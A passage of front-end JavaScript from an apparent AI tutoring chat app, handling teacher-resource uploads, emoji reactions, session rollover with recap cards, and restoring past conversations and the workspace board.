                handleFileUpload(e.dataTransfer.files); // Handle all dropped files
                const fileCount = e.dataTransfer.files.length;
                showToast(`Added ${fileCount} file${fileCount > 1 ? 's' : ''}`, 3500);
                e.dataTransfer.clearData();
            }
        });
    }

    /**
     * Fetch a teacher resource by ID and feed it into the file upload pipeline,
     * exactly as if the student had dragged the PDF file from their computer.
     */
    window.fetchAndUploadTeacherResource = async function fetchAndUploadTeacherResource(resourceId, resourceName) {
        showToast(`Loading "${resourceName}"...`, 2500);
        try {
            const response = await fetch(`/api/teacher-resources/download/${resourceId}`);
            if (!response.ok) throw new Error(`Server returned ${response.status}`);

            const blob = await response.blob();
            const mimeType = blob.type || 'application/pdf';

            // Build a proper filename — keep the extension if the resource name already has one
            const hasExt = /\.(pdf|png|jpg|jpeg|webp)$/i.test(resourceName);
            const filename = hasExt ? resourceName : `${resourceName}.pdf`;

            const file = new File([blob], filename, { type: mimeType });
            handleFileUpload([file]);
            showToast(`"${resourceName}" added to chat!`, 3500);
        } catch (err) {
            console.error('[TeacherResource] Failed to load resource for drag-drop:', err);
            showToast('Could not load the resource. Try "Ask Tutor About This" instead.', 3500);
        }
    }

    // ============================================
    // Tutor unlock celebration is now in modules/gamification.js

    // ============================================
    // EMOJI REACTION SYSTEM
    // ============================================
    const REACTION_EMOJIS = ['❤️', '👍', '😂', '🔥', '🎉', '💯'];

    function showEmojiPicker(messageBubble, reactionDisplay) {
        // Remove any existing picker
        const existingPicker = document.querySelector('.emoji-picker-popup');
        if (existingPicker) existingPicker.remove();

        // Create picker
        const picker = document.createElement('div');
        picker.className = 'emoji-picker-popup';

        REACTION_EMOJIS.forEach(emoji => {
            const emojiBtn = document.createElement('button');
            emojiBtn.className = 'emoji-option';
            emojiBtn.textContent = emoji;
            emojiBtn.addEventListener('click', () => {
                addReaction(messageBubble, reactionDisplay, emoji);
                picker.remove();
            });
            picker.appendChild(emojiBtn);
        });

        messageBubble.appendChild(picker);

        // Close picker when clicking outside
        setTimeout(() => {
            const closeHandler = (e) => {
                if (!picker.contains(e.target)) {
                    picker.remove();
                    document.removeEventListener('click', closeHandler);
                }
            };
            document.addEventListener('click', closeHandler);
        }, 0);
    }

    async function addReaction(messageBubble, reactionDisplay, emoji) {
        const messageIndex = parseInt(messageBubble.dataset.messageIndex);
        if (isNaN(messageIndex)) {
            console.error('Message index not found');
            return;
        }

        // Check if already has this reaction
        const existingReaction = reactionDisplay.querySelector('.reaction-emoji');
        const isRemoving = existingReaction && existingReaction.textContent === emoji;

        try {
            // Send to backend
            const response = await csrfFetch('/api/chat/reaction', {
                method: 'PATCH',
                headers: { 'Content-Type': 'application/json' },
                credentials: 'include',
                body: JSON.stringify({
                    messageIndex,
                    reaction: isRemoving ? null : emoji
                })
            });

            if (!response.ok) {
                throw new Error('Failed to save reaction');
            }

            // Update UI
            if (isRemoving) {
                // Remove reaction
                existingReaction.remove();
                reactionDisplay.classList.remove('has-reaction');
            } else {
                // Clear previous reaction and add new one
                reactionDisplay.innerHTML = '';
                const reactionEmoji = document.createElement('span');
                reactionEmoji.className = 'reaction-emoji';
                reactionEmoji.textContent = emoji;
                reactionEmoji.addEventListener('click', () => {
                    addReaction(messageBubble, reactionDisplay, emoji); // Remove on click
                });
                reactionDisplay.appendChild(reactionEmoji);
                reactionDisplay.classList.add('has-reaction');
            }
        } catch (error) {
            console.error('Error saving reaction:', error);
            showToast('Failed to save reaction', 3500);
        }
    }

    /**
     * The server started a new conversation because the previous one went idle
     * past the session window (utils/sessionWindow.js). The tab may have been
     * open the whole time, still showing that session's transcript and still
     * holding its work on the board — none of which belongs to the new session.
     *
     * Everything before the message the student just sent is removed, so their
     * own turn survives and the reply lands on a clean surface.
     */
    function applySessionRollover(conversationId, recap) {
        if (conversationId) window.currentConversationId = conversationId;

        if (chatBox) {
            // The student's just-sent bubble is the boundary: it already belongs
            // to the NEW session, so keep it and everything after it.
            const containers = chatBox.querySelectorAll('.message-container');
            let boundary = null;
            for (let i = containers.length - 1; i >= 0; i--) {
                if (containers[i].classList.contains('user')) { boundary = containers[i]; break; }
            }
            if (boundary) {
                while (boundary.previousSibling) chatBox.removeChild(boundary.previousSibling);
            } else {
                chatBox.innerHTML = '';
            }
            // Closure beat: the last session's work doesn't just vanish — a
            // small recap card marks what they accomplished before the fresh
            // start. Server-built from the conversation that rolled.
            if (recap && (recap.solved > 0 || recap.minutes > 0)) {
                const card = document.createElement('div');
                card.className = 'session-recap-card';
                card.setAttribute('role', 'note');
                card.style.cssText = 'margin:10px auto 14px;max-width:420px;padding:10px 16px;border-radius:12px;background:rgba(109,94,240,0.08);border:1px solid rgba(109,94,240,0.25);font-size:13px;text-align:center;color:inherit;';
                const bits = [];
                if (recap.solved > 0) bits.push(`<strong>${recap.solved}</strong> solved`);
                if (recap.minutes > 0) bits.push(`${recap.minutes} min`);
                card.innerHTML = `📋 Last session${recap.topic ? ` — <strong>${String(recap.topic).replace(/[<>&]/g, '')}</strong>` : ''}: ${bits.join(' · ')}. Nice work — fresh page today.`;
                chatBox.insertBefore(card, chatBox.firstChild);
            }
            try { updateChatWatermark(); } catch { /* non-blocking */ }
        }

        // Combo streaks are per-session, same as on an explicit switch.
        try { resetCombo(); } catch { /* non-blocking */ }

        // The board is the other surface holding the old session's work.
        if (window.LWS_CHAT && typeof window.LWS_CHAT.reset === 'function') {
            try { window.LWS_CHAT.reset(); } catch (err) { console.error('[chat] board reset failed:', err); }
        }
        // Legacy board, for the flag-off case (it's hidden when LWS owns the slot).
        if (window.BoardCommandHandler && typeof window.BoardCommandHandler.executeBoardCommands === 'function') {
            try { window.BoardCommandHandler.executeBoardCommands([{ action: 'clear' }]); } catch { /* board not mounted */ }
        }

        console.log('[chat] session rolled over — cleared previous session from view');
    }

    /**
     * Update chat display when switching sessions
     * Called by sidebar.js when user clicks on a session
     */
    window.updateChatForSession = function(conversation, messages) {
        console.log('[updateChatForSession] Switching to conversation:', conversation);

        // Track current conversation ID globally
        window.currentConversationId = conversation._id;

        // Clear current chat
        if (chatBox) {
            chatBox.innerHTML = '';
            messageIndexCounter = 0; // Reset message counter
            updateChatWatermark(); // Mark chat as empty for watermark
        }

        // Combo meter resets on conversation switch (session boundary).
        try { resetCombo(); } catch { /* non-blocking */ }

        // Display session header if it's a topic-based conversation
        if (conversation.conversationType === 'topic' && conversation.topic) {
            const headerDiv = document.createElement('div');
            headerDiv.className = 'session-header';
            headerDiv.style.cssText = `
                text-align: center;
                padding: 20px;
                margin: 20px 0;
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                border-radius: 12px;
                color: white;
            `;
            headerDiv.innerHTML = `
                <h2 style="margin: 0; font-size: 1.5em;">
                    ${conversation.topicEmoji || '📚'} ${conversation.name || conversation.topic}
                </h2>
            `;
            chatBox.appendChild(headerDiv);
        }

        // Load and display messages
        if (messages && messages.length > 0) {
            messages.forEach(msg => {
                // Work-check messages render as full breakdown cards
                // instead of plain user bubbles.
                if (msg.workCheckId) {
                    renderHistoricalWorkCheck(msg.workCheckId);
                    return;
                }
                const sender = msg.role === 'user' ? 'user' : 'ai';
                // Re-render uploaded attachments from their persisted reference;
                // the bytes are served on demand (auth + ownership enforced).
                const histAttachments = (msg.attachments || []).map(a => ({
                    url: `/api/student/uploads/${a.uploadId}/file`,
                    fileType: a.fileType
                }));
                // Restored tutor messages get the same visual pass a live
                // reply does (inlineChatVisuals → leftover-tag strip), or
                // every [POINTS:…]/[FUNCTION_GRAPH:…] came back as raw text
                // on reload (student audit 2026-10-15).
                let content = msg.content;
                let hasVisuals = false;
                if (sender === 'ai' && typeof content === 'string') {
                    if (window.inlineChatVisuals) {
                        try {
                            const r = window.inlineChatVisuals.processMessage(content);
                            content = r.html;
                            hasVisuals = r.hasVisuals;
                        } catch (e) { console.error('[History] visual render failed', e); }
                    }
                    if (window.StripVisualTags) {
                        try { content = window.StripVisualTags.stripUnrenderedVisualTags(content); } catch (_) { /* keep text */ }
                    }
                }
                const before = chatBox.lastElementChild;
                historyAuthorTutorId = sender === 'ai' ? (msg.tutorId || null) : null;
                try {
                    appendMessage(content, sender, null, false, histAttachments, msg.timestamp || null);
                } finally {
                    historyAuthorTutorId = null;
                }
                if (hasVisuals && window.inlineChatVisuals && chatBox.lastElementChild !== before) {
                    const el = chatBox.lastElementChild;
                    setTimeout(() => {
                        try {
                            window.inlineChatVisuals.initializeVisuals(el);
                            if (typeof renderMathInElement === 'function') renderMathInElement(el);
                        } catch (e) { console.error('[History] visual init failed', e); }
                    }, 100);
                }
                // Stamp when this message was sent. The Living Workspace seals
                // each finished problem back into the transcript on hydrate
                // (chat-workspace.js placeSealed) and needs these to put the
                // work where it actually happened — without them every replayed
                // card piles up at the end, after messages that came later.
                const added = chatBox.lastElementChild;
                if (added && added !== before && msg.timestamp) {
                    const ts = Date.parse(msg.timestamp);
                    if (Number.isFinite(ts)) added.setAttribute('data-ts', String(ts));
                }
            });

            // Scroll to bottom
            setTimeout(() => {
                chatBox.scrollTop = chatBox.scrollHeight;
            }, 100);
        }
        // No messages yet: render NOTHING. The caller owns the greeting.
        //
        // This block used to append a static "Welcome to your <topic> session!"
        // bubble for an empty 'topic' conversation — directly contradicting its
        // own comment about not duplicating the caller's greeting. And
        // `conversationType: 'topic'` has exactly one writer in the whole
        // codebase (utils/courseConversation.js), so "topic" means "course",
        // always: the placeholder fired only in the one case where
        // activateCourse / enrollInCourse were about to call
        // sendCourseGreeting() anyway. Every entry into an empty course sitting
        // painted a fake greeting and then the real one underneath it — one of
        // the duplicate assistant bubbles in the owner's report. Empty course
        // sittings became MORE common once the login-scoped roll landed, so
        // this had to go rather than be worked around.
        //
        // The gradient session header above still renders — that is a course
        // banner, not a greeting.

        // Rebuild the workspace board to match this conversation: finished
        // problems return to the rail, the in-progress one lands back in focus.
        // A conversation with no board history hydrates to an empty board, so
        // the previous session's work never bleeds across a switch.
        if (window.LWS_CHAT && typeof window.LWS_CHAT.hydrate === 'function') {
            try { window.LWS_CHAT.hydrate(conversation.boardLedger || null); }
            catch (err) { console.error('[updateChatForSession] board hydrate failed:', err); }
        }
        // Source Cards: this conversation's uploads dock onto the board,
        // derived from the messages' attachment refs (spec §5.1).
        if (window.LWS_CHAT && typeof window.LWS_CHAT.setSourcesFromMessages === 'function') {
            try { window.LWS_CHAT.setSourcesFromMessages(messages || []); }
            catch (err) { console.error('[updateChatForSession] source dock failed:', err); }
        }

        console.log('[updateChatForSession] Loaded', messages?.length || 0, 'messages');
    };

    function escapeHtml(text) {
        if (!text) return '';
        const div = document.createElement('div');
        div.textContent = text;
        return div.innerHTML;
    }

    initializeApp();
});
